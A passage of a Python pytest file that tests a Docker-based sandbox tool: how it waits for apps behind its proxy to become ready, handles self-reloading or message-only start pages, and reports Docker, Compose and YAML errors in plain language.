@pytest.mark.parametrize("first", [(500, OURS), (200, "reloads")])
def test_an_app_that_is_too_slow_at_the_last_try_is_still_tested(wait, first):
    # It works, so one lost answer may not stop the run. An app that is gone gives a 502.
    if first[1] == "reloads":
        first = 200, HTML, '<meta http-equiv="refresh" content="5"><p>...</p>'
    assert len(wait(first, (None, {}), timeout=1)) > 1


def test_an_app_that_never_says_anything_is_not_ready(wait):
    with pytest.raises(SandboxError, match="did not answer"):
        wait((None, {}), timeout=1)


HTML = {**OURS, "Content-Type": "text/html; charset=utf-8"}


@pytest.mark.parametrize(
    ("headers", "body"),
    [
        (HTML, '<!doctype html><meta http-equiv="refresh" content="5"><h1>Wird gestartet...</h1>'),
        (HTML, "<!doctype html><meta content='3; url=/' http-equiv=Refresh><p>Bezig...</p>"),
        ({**HTML, "Refresh": "5"}, "<!doctype html><p>Cargando...</p>"),
    ],
)
def test_a_start_page_that_reloads_itself_is_waited_for(wait, headers, body):
    messages = []
    ready = (200, HTML, '<!doctype html><form><input type="password"></form>')
    seen = wait((200, headers, body), (200, headers, body), ready, tell=messages.append)
    assert seen == [request_value("s3cret")] * 3
    assert len(messages) == 1


@pytest.mark.parametrize(
    ("headers", "body"),
    [
        # A meta refresh to another page is a redirect, not a waiting page.
        (HTML, '<!doctype html><meta http-equiv="refresh" content="0; url=/login">'),
        # A page with a form or a link is already usable, even if it refreshes itself.
        (HTML, '<!doctype html><meta http-equiv="refresh" content="30"><a href="/login">Hi</a>'),
        (HTML, '<!doctype html><meta http-equiv="refresh" content="30"><form></form>'),
        # An SPA shell or inline script without a Refresh header/meta is ready at once.
        (HTML, '<!doctype html><div id="app"></div><script src="/app.js"></script>'),
        (
            HTML,
            "<!doctype html><p>...</p><script>setTimeout(() => location.reload(), 2000)</script>",
        ),
        # Plain text or JSON is never mistaken for a reloading HTML page.
        ({**OURS, "Content-Type": "text/plain"}, '<meta http-equiv="refresh" content="5">'),
    ],
)
def test_a_normal_start_page_is_ready_at_once(wait, headers, body):
    messages = []
    assert wait((200, headers, body), timeout=0.4, tell=messages.append) == [
        request_value("s3cret")
    ]
    assert messages == []


def test_a_start_page_that_never_stops_reloading_still_goes_on(wait, monkeypatch):
    # A dashboard that always refreshes itself must not cost the full 120s timeout.
    monkeypatch.setattr(sandbox, "ERROR_WAIT", 0.6)
    messages = []
    reloading = (200, HTML, '<meta http-equiv="refresh" content="5"><p>...</p>')
    started = time.monotonic()
    seen = wait(reloading, timeout=10, tell=messages.append)
    assert time.monotonic() - started < 3
    assert len(seen) >= 2
    assert len(messages) == 1


MOMENT = 200, HTML, "One moment, almost there"
NOTHING_YET = 404, HTML, "<title>Error</title><pre>Cannot GET /</pre>"


@pytest.mark.parametrize(
    "body",
    [
        "One moment, almost there",
        "<!doctype html><style>p { color: red }</style><img src='/logo.png'><p>Even geduld...</p>",
        "<!-- <a href='/login'>Log in</a> --><h1>...</h1>",
        "",
    ],
)
def test_a_start_page_where_nobody_can_do_anything_is_waited_for(wait, body):
    # Some apps give a 200 with a short message while they start, and then a 404 for a moment.
    messages = []
    ready = 200, HTML, '<!doctype html><script src="/app.js"></script>'
    moment = 200, {**HTML, "Content-Length": str(len(body))}, body
    seen = wait(moment, moment, NOTHING_YET, NOTHING_YET, ready, tell=messages.append)
    assert len(seen) == 5
    assert len(messages) == 1


@pytest.mark.parametrize(
    "body",
    [
        '<a href="/login">Log in</a>',
        "<A HREF=/login>Log in</A>",
        "<form><input name=code></form>",
        "<input name=code>",
        "<button>Start</button>",
        '<p onclick="start()">Start</p>',
        '<iframe src="/app"></iframe>',
        "<script>start()</script>",
        '<meta http-equiv="refresh" content="0; url=/login">',
    ],
)
def test_a_small_start_page_with_something_to_do_is_ready_at_once(wait, body):
    messages = []
    assert len(wait((200, HTML, body), timeout=0.4, tell=messages.append)) == 1
    assert messages == []


@pytest.mark.parametrize("then", [MOMENT, NOTHING_YET])
def test_an_app_with_only_a_message_on_its_start_page_is_still_tested(wait, monkeypatch, then):
    monkeypatch.setattr(sandbox, "ERROR_WAIT", 0.6)
    messages = []
    started = time.monotonic()
    assert len(wait(MOMENT, then, timeout=10, tell=messages.append)) >= 2
    assert time.monotonic() - started < 3
    assert len(messages) == 1


@pytest.mark.parametrize("ready", [(302, OURS), (401, OURS), (403, OURS)])
def test_after_a_message_any_other_answer_is_ready(wait, ready):
    assert len(wait(MOMENT, ready)) == 2


def test_a_message_that_sends_you_to_another_page_is_ready(wait):
    assert len(wait((200, {**HTML, "Refresh": "0; url=/login"}, "One moment"))) == 1


def test_another_part_of_the_app_can_have_only_a_message(wait):
    # Nobody opens the start page of an API, so it often has only its name on it.
    assert len(wait(MOMENT, host="localhost:8000")) == 1


def test_an_app_that_stops_answering_after_a_message_is_not_ready(wait):
    with pytest.raises(SandboxError, match="did not answer"):
        wait(MOMENT, NOT_YET, timeout=1)


def test_no_start_page_in_tests_apps_looks_like_a_waiting_page():
    # None of our real test apps should cost extra time in wait_until_ready.
    from pathlib import Path

    apps = Path(__file__).parent / "apps"
    checked = 0
    for file in sorted(apps.rglob("*.py")):
        text = file.read_text(encoding="utf-8")
        # Extract any triple-quoted HTML strings defined in the test app servers.
        for block in re.findall(r'"""(.*?)"""', text, re.S):
            if "<" in block:
                assert not sandbox._is_reloading_page(block), file
                checked += 1
    assert checked >= 10


@pytest.mark.parametrize(
    "headers",
    [{}, {"X-Unlatched-Answer": "wrong"}, {"Server": "mitmproxy 12.3.2"}, "everything back"],
)
def test_another_program_on_our_port_is_never_the_app(wait, headers):
    # If our proxy stops, its port is free for everyone.
    with pytest.raises(SandboxError, match="another program"):
        wait(NOT_YET, (200, headers))


@pytest.mark.parametrize(
    ("info", "address"),
    [
        ({"SecurityOptions": ["name=apparmor,profile=default", "name=cgroupns"]}, ""),
        ({"SecurityOptions": None}, ""),
        # The same computer, by an address. Some people have a filter in front of Docker.
        ({"Name": "this-box"}, "tcp://127.0.0.1:2375"),
        ({"Name": "this-box"}, "tcp://192.168.1.5:2375"),
        # An app or image called rootless says nothing about Docker.
        ({"OperatingSystem": "Rootless Linux", "SecurityOptions": ["name=rootless-app"]}, ""),
        ({}, ""),
    ],
)
def test_a_normal_docker_is_never_refused(monkeypatch, info, address):
    def fake_run(args, **_):
        text = json.dumps(info) if args[1] == "info" else address or "unix:///var/run/docker.sock"
        return SimpleNamespace(returncode=0, stdout=text, stderr="")

    monkeypatch.setattr(sandbox, "_run", fake_run)
    monkeypatch.setattr(sandbox.socket, "gethostname", lambda: "this-box")
    sandbox.check_docker()


def test_a_question_to_docker_that_fails_does_not_stop_the_run(monkeypatch):
    # The next command says what is wrong, if something is.
    failed = SimpleNamespace(returncode=1, stdout="", stderr="unknown flag")
    monkeypatch.setattr(sandbox, "_run", lambda *args, **_: failed)
    sandbox.check_docker()


def test_we_can_see_if_our_own_proxy_still_runs(monkeypatch):
    for states, runs in (["running"], True), (["exited"], False), (["dead"], False), ([], False):
        monkeypatch.setattr(sandbox, "_states", lambda run_id, name, now=states: now)
        assert sandbox.proxy_runs("0123456789ab") == runs


def test_a_proxy_that_never_gets_an_answer_is_not_ready(wait):
    with pytest.raises(SandboxError, match="did not answer"):
        wait(NOT_YET, timeout=1)


@pytest.mark.parametrize("content_type", ["", "text/html"])
@pytest.mark.parametrize("encoding", ["identity", "gzip"])  # we don't unpack it either
def test_a_start_page_that_never_ends_is_ready_at_once(
    endless, monkeypatch, encoding, content_type
):
    endless.encoding = encoding
    endless.content_type = content_type
    monkeypatch.setattr(sandbox, "secret", lambda run_id: "s3cret")
    monkeypatch.setattr(sandbox, "_states", lambda run_id, name: ["running"])
    started = time.monotonic()
    sandbox.wait_until_ready("0123456789ab", f"http://127.0.0.1:{endless.server_port}", "web")
    assert time.monotonic() - started < 3
    time.sleep(0.5)
    # It stopped reading too, and doesn't only leave it for later.
    sent = endless.sent
    time.sleep(0.5)
    assert endless.sent == sent


def test_a_trickling_html_start_page_is_ready_within_two_seconds(monkeypatch):
    # One byte every 0.25s stays below the size limit and the per-chunk timeout, so total time
    # must also be bounded.
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("X-Unlatched-Answer", "s3cret")
            self.end_headers()
            end = time.monotonic() + 8
            with contextlib.suppress(OSError):
                while time.monotonic() < end:
                    self.wfile.write(b"x")
                    self.wfile.flush()
                    time.sleep(0.25)

        def log_message(self, *args):
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    server.daemon_threads = True
    Thread(target=server.serve_forever, daemon=True).start()
    try:
        monkeypatch.setattr(sandbox, "secret", lambda run_id: "s3cret")
        monkeypatch.setattr(sandbox, "_states", lambda run_id, name: ["running"])
        started = time.monotonic()
        sandbox.wait_until_ready("0123456789ab", f"http://127.0.0.1:{server.server_port}", "web")
        assert time.monotonic() - started < 3.5
    finally:
        server.shutdown()
        server.server_close()


def test_the_sandbox_never_gets_a_port_from_the_compose_file(monkeypatch):
    # The proxy would send requests to our own address to another part of the app.
    ports = iter([8000, 8001, 40000])
    server = SimpleNamespace(getsockname=lambda: ("127.0.0.1", next(ports)))
    monkeypatch.setattr(socket, "create_server", lambda *_: contextlib.nullcontext(server))
    assert sandbox.free_port(avoid={8000, 8001}) == 40000


def test_missing_docker_gives_a_clear_error(monkeypatch, tmp_path):
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("USERPROFILE", str(tmp_path))

    def missing(*args, **options):
        raise FileNotFoundError(2, "No such file or directory", args[0][0])

    monkeypatch.setattr(sandbox.subprocess, "Popen", missing)
    with pytest.raises(SandboxError, match="Docker is not installed"):
        sandbox.docker("ps")
    compose = tmp_path / "docker-compose.yml"
    compose.write_text("services: {web: {image: a}}\n")
    with pytest.raises(SandboxError, match="Docker is not installed"):
        sandbox.parse_compose(compose)
    # Other commands keep their own error, such as `ip` in `_host_addresses`.
    with pytest.raises(FileNotFoundError):
        sandbox._run(["ip", "address"])


@pytest.mark.parametrize(
    "stderr",
    [
        "docker: 'compose' is not a docker command.\nSee 'docker --help'",
        "unknown command: docker compose",
    ],
)
def test_missing_compose_plugin_gives_a_clear_error(monkeypatch, tmp_path, stderr):
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("USERPROFILE", str(tmp_path))
    monkeypatch.setattr(
        sandbox,
        "_run",
        lambda args, **options: SimpleNamespace(returncode=1, stdout="", stderr=stderr),
    )
    compose = tmp_path / "docker-compose.yml"
    compose.write_text("services: {web: {image: a}}\n")
    with pytest.raises(SandboxError, match="Docker Compose is not installed"):
        sandbox.parse_compose(compose)
    with pytest.raises(SandboxError, match="Docker Compose is not installed"):
        sandbox.docker("compose", "version")


def test_folder_stays_when_docker_fails_after_something_may_have_been_made(monkeypatch, state_dir):
    # Rule 4: once Docker may have created containers or networks, keep the folder so `clean` knows.
    run_id = sandbox.new_run_id()
    folder = sandbox.create_run_dir(run_id)
    sandbox.recording_file(run_id).write_text("session=1")
    sandbox._untouched.discard(run_id)
    err = (
        "Cannot connect to the Docker daemon at unix:///nowhere.sock. Is the docker daemon running?"
    )
    monkeypatch.setattr(
        sandbox,
        "_run",
        lambda args, **options: SimpleNamespace(returncode=1, stdout="", stderr=err),
    )
    with pytest.raises(SandboxError, match="Is Docker running"):
        sandbox.cleanup(run_id)
    assert sandbox.leftover_runs() == [run_id]
    assert not any(path.is_file() for path in folder.rglob("*"))


@pytest.mark.parametrize(
    "stderr",
    [
        "Error response from daemon: driver failed programming external connectivity: "
        "permission denied",
        "Error response from daemon: error while creating mount source path '/var/lib/docker/x': "
        "permission denied",
        "Error response from daemon: dial unix /run/containerd/containerd.sock: "
        "connect: connection refused",
    ],
)
def test_daemon_errors_are_not_mistaken_for_unreachable_docker(monkeypatch, stderr):
    # Docker answered these itself, so telling the user to start Docker or join `docker` is wrong.
    monkeypatch.setattr(
        sandbox,
        "_run",
        lambda args, **options: SimpleNamespace(returncode=1, stdout="", stderr=stderr),
    )
    with pytest.raises(SandboxError) as error:
        sandbox.docker("run", "x")
    assert "docker` group" not in str(error.value)
    assert "Is Docker running" not in str(error.value)
    assert stderr in str(error.value)


def test_wrong_path_folder_and_bad_yaml_give_plain_errors(tmp_path):
    missing = tmp_path / "does-not-exist.yml"
    with pytest.raises(sandbox.ComposeError) as error:
        sandbox.parse_compose(missing)
    assert str(error.value) == f"File not found: {missing}"
    assert "Errno" not in str(error.value)

    folder = tmp_path / "myapp"
    folder.mkdir()
    with pytest.raises(sandbox.ComposeError) as error:
        sandbox.parse_compose(folder)
    assert f"{folder} is a folder." in str(error.value)
    assert str(folder / "docker-compose.yml") in str(error.value)
    assert "Errno" not in str(error.value)

    broken = folder / "broken.yml"
    broken.write_text("services:\n  web: [1, 2\n")
    with pytest.raises(sandbox.ComposeError) as error:
        sandbox.parse_compose(broken)
    assert '"broken.yml"' in str(error.value)
    assert "<unicode string>" not in str(error.value)


def test_slow_image_download_tells_what_it_is_doing_without_a_terminal(monkeypatch):
    monkeypatch.setattr(sandbox, "PULL_HEARTBEAT", 0.05)
    monkeypatch.setattr(sandbox.sys.stdout, "isatty", lambda: False)

    def slow_pull(args, **options):
        if args[1] == "image":
            return SimpleNamespace(returncode=1, stdout="", stderr="No such image")
        time.sleep(0.16)
        return SimpleNamespace(returncode=0, stdout="", stderr="")

    monkeypatch.setattr(sandbox, "_run", slow_pull)
    messages = []
    sandbox.pull_images(["me/app:1"], tell=messages.append)
    assert messages[0] == "Downloading me/app:1..."
    assert "Still downloading..." in messages[1:]
